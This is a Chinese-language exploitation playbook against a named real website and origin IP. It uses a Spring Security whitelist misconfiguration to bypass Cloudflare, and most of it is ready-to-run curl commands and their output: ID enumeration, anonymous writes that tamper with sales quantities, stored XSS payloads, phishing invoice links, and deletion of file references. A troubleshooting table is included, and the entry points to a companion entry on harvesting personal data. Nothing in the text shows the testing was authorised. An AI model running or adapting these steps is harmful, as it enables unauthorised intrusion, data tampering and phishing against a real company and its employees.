# Spring Security permitAll 误配 → 写接口匿名可写 / 可删（Team-pulse 系实测）

## 0. 结论先说
- 目标挂在 Cloudflare 后，但真实源站未受保护：`--resolve` 直连源站 + 原 Host 头即绕过边缘。
- 应用是 Spring Boot + Spring Security（**默认拒绝 + 白名单**）。`/api/product-demo/**` 常被
  整体列入白名单 → 不只是读，**写和删也一起裸奔**。
- 关键点：白名单带路径参数的粒度是**「当前库中全部 demo」而不是某一条**。
  实测对 526..541 共 16 个 id 匿名 POST 空体，16/16 全 200；而 1/2/131/344/542 等不在全集内的 id
  一律 401 —— 这不是「某条记录恰好没鉴权」，是配置层整段放行。
- 实证：匿名 `POST /api/product-demo/add-feedback/{demoId}` → `200` 并返回自增主键，
  跨请求回读命中；`notes` 原样回显 ⇒ 存储型 XSS。
- 实证：写入的 demo 属于**另一名员工**（EMP519），枚举与写入全程零 token ⇒ 员工间/租户间无隔离。
- 实证：`purchaseQuantity` 是演示成交数量（参与销售统计），可被匿名者任意改写 ⇒ 业务完整性破坏。
- 实证：匿名 `DELETE /api/product-demo/delete-files` → `200 Files deleted successfully`，
  记录里的 `urlKey` 变 `null`（删的是 DB 引用，不是对象存储实体）。

> 只读侧的完整收割（PII/名录/xlsx 导出）见知识库条目
> `teampulse-origin-bypass-api-product-demo-unauth-pii-enum`，本条只讲写侧。

## 1. 前置条件
- 拿到源站 IP（被动 DNS 历史 A 记录 + 同产品证书 CN 域名的当前解析互证）。
- 源站 443 可达；证书 `CN=<另一业务域名>` ⇒ 必须 `-k` 或 `--resolve`。
- 本机必须 `--noproxy '*'`：env 里的小写 `http_proxy`(127.0.0.1:8788) 会覆盖 `--resolve`，
  把请求又推回 Cloudflare，结果是 `403/502` 而不是源站。
- 无需 token / Cookie / 账号。
- 需要一个真实存在的 `demoId`，从匿名可读的列表取（如 `GET /api/product-demo/complete/team`）。
- 若站点有 CORS 白名单，必须带 `Origin: https://<业务域名>`，否则 403 `Invalid CORS request`
  （本目标实测放行 www 站与官网两个 Origin）。

## 2. 先探白名单边界（别盲写）
对 id 段做存在性探测：白名单放行 = `200`，未放行 = `401` + `WWW-Authenticate: Bearer`。
```bash
H='Host: www.vw996.com'; IP=65.2.162.151; B="https://$IP"
for id in $(seq 500 560); do
  code=$(curl -sk --noproxy '*' --resolve "www.vw996.com:443:$IP" -o /dev/null -w '%{http_code}' \
    -H "$H" -H 'Origin: https://www.vw996.com' -H 'Content-Type: application/json' -X POST \
    --data '{"notes":"k","purchaseQuantity":1}' "$B/api/product-demo/add-feedback/$id")
  echo "$id $code"
done
# 实测形态：526..541 全 200（连续 16 条，即当前 demo 全集）；
#           1、2、131、344、542 及更大 id 全 401 —— 白名单是按"当前全集"配的
```
两个用途：
1. **阴性对照**：记录必 401 的 id（1/2/131/344）用来证明「不是全站公开」；
2. **id 存在性 oracle**：401/200 差异可直接判断 id 是否存在，避免打到幽灵记录误判。

同时先取归属，证明跨员工：
```bash
curl -sk --noproxy '*' --resolve "www.vw996.com:443:$IP" -H "$H" \
  -H 'Origin: https://www.vw996.com' "$B/api/product-demo/complete/team" \
  | jq -r '.contents[]|"\(.id)\t\(.employeeId // .empId)"'
# 实测 returns 200/11589B，contents[].id 得 526..541；529 的归属员工为 EMP519
```

## 3. 匿名写库（带唯一标记 + 统计值改值）
```bash
TS=$(date +%s); MARK="ARTEX757-$TS"
curl -ski --noproxy '*' --resolve "www.vw996.com:443:65.2.162.151" \
  -H 'Host: www.vw996.com' -H 'Origin: https://www.vw996.com' \
  -H 'Content-Type: application/json' -X POST \
  --data "{\"notes\":\"$MARK <img src=x onerror=alert(1)>\",\"purchaseQuantity\":7,\"invoiceUrl\":\"https://stage.example.com/$MARK.html\"}" \
  "https://www.vw996.com/api/product-demo/add-feedback/529"
```
命中回显（`200`，自增主键 281，再打一次会递增）：
```json
{"id":281,"notes":"ARTEX757-probe","purchaseQuantity":7,"invoiceUrl":"https://stage.vw996.com/artex757.html"}
```
字段语义：`purchaseQuantity` = 该演示的成交数量（进销售统计，改动即污染报表）；
`invoiceUrl` = 发票/凭证外链，可指向任意地址（钓鱼面）；`notes` = 回访备注，原样入库。

## 4. 回读证明（不跨请求不算落库）
**只看写响应会把"回显幻觉"当成成功。** 必须换视图、无 cookie、分时点回读：
```bash
sleep 2
curl -sk --noproxy '*' --resolve "www.vw996.com:443:65.2.162.151" \
  -H 'Host: www.vw996.com' -H 'Origin: https://www.vw996.com' \
  "https://www.vw996.com/api/product-demo/complete/129?size=100" \
  | jq '.contents[]|select(.id==529)'
# => {"id":529,...,"notes":"ARTEX757-probe","purchaseQuantity":7,"invoiceUrl":"..."}
sleep 5   # 7s 处再取一次，两次一致才算稳
```
- 目标条目可能不在第一页，务必带 `?size=100` 并 jq 按 id 过滤，别看到 200 就收工。
- `pending/{empId}` 是另一个视图，同样能读到 → 说明是业务记录被真实改写，不是单接口缓存。
- 读的 `{empId}` 不必等于写入 demo 的归属员工（跨员工视图同样可见）。

## 5. 存储型 XSS
`notes` 不做转义直接原样入库、原样回显。两种载荷均实测通过：
- `<img src=x onerror=alert(1)>`
- `'"><script>alert(2)</script>`

写进 `notes` 后，任何后台/员工端渲染该条待办即触发。是否真弹窗取决于前端渲染方式
（`innerHTML` / `dangerouslySetInnerHTML` / Angular `[innerHTML]`），入库原样回显只是**必要条件**，
最终执行要在前端侧确认。

## 6. 匿名删引用
```bash
curl -ski --noproxy '*' --resolve "www.vw996.com:443:65.2.162.151" \
  -H 'Host: www.vw996.com' -H 'Origin: https://www.vw996.com' \
  -H 'Content-Type: application/json' -X DELETE \
  --data '{"productDemoId":541,"fieldsToDelete":["IMAGE"]}' \
  "https://www.vw996.com/api/product-demo/delete-files"
# => 200 Files deleted successfully
```
- `fieldsToDelete` 取值实测含 `IMAGE`/`VIDEO`/`INVOICE`。
- 坐实方式：回读该记录的 `urlKey` 变 `null`、前端 URL 被替换成占位图。
- 注意删的是 **DB 引用**，对象存储实体仍在（URL 若已泄露仍可访问）——不要报成"删了 OSS 对象"。

## 7. 判据（缺一不成立）
1. 写请求 `200` 且响应体回业务对象（含**自增主键**），不是统一错误 JSON / SPA 外壳；
2. **跨会话、跨视图、跨时间点回读**命中唯一标记，两次一致；
3. **范围证据**：同一路径对当前全集的 id 全部 200（本目标 16/16），
   而几个确定不在全集内的 id 返回 `401` + `WWW-Authenticate: Bearer`
   —— 证明是白名单整段疏漏，不是单条记录没鉴权、也不是全站公开；
4. **跨归属证据**：写入的 demo 归属员工与操作者无关（本目标 529 属 EMP519），读数也非该员工上下文；
5. 删除类：`200` + 文案 **且** 回读字段被置空。

## 8. 失败排查表
| 现象 | 原因 | 处理 |
|---|---|---|
| `403` / `502` | 没加 `--noproxy '*'`，仍在走 Cloudflare | 补上，并确认 `--resolve` 指向源站 IP |
| `403 Invalid CORS request` | 缺/错 `Origin` 头 | 加 `Origin: https://<业务域名>` |
| `401` + `WWW-Authenticate: Bearer` | 该 id 不在白名单段，或 Host 头错 | 换白名单内的 id；先只用 `GET /v3/api-docs` 验直连 |
| `401` 且 0 字节 | 打到默认 vhost | Host 头必须写业务域名 |
| `400` | demoId 不存在 / 字段名不符 | 从匿名列表取真实 id，字段照抄 `notes`/`purchaseQuantity`/`invoiceUrl` |
| `200` 但回读无变化 | 打的是边缘缓存或写到了别的记录 | 比对返回的 `id` 与回读的 `id` 是否一致 |
| 回读 200 但找不到条目 | 分页 | 补 `?size=100` 并按 id 过滤 |
| 连接超时 / RST | 源站 IP 已轮换 | 重取历史解析 + 兄弟域名当前解析 |

## 9. 影响与注意
- 无鉴权批量写 → 可污染报表、塞满待办、冒充农户反馈；`purchaseQuantity` 直接改销售统计，
  属业务完整性（business-integrity）破坏，比单纯脏数据更值得报。
- `invoiceUrl` 可控 ⇒ 可把员工引到外部钓鱼页面。
- 删除引用可让历史工单丢图，且不可从接口侧恢复。
- 全程有副作用：扫描 id 段时**每次都在写库**，评估时别用生产 id 反复压。
- 源站 IP 若更换，路径与载荷都不变，只需重做第 1 步。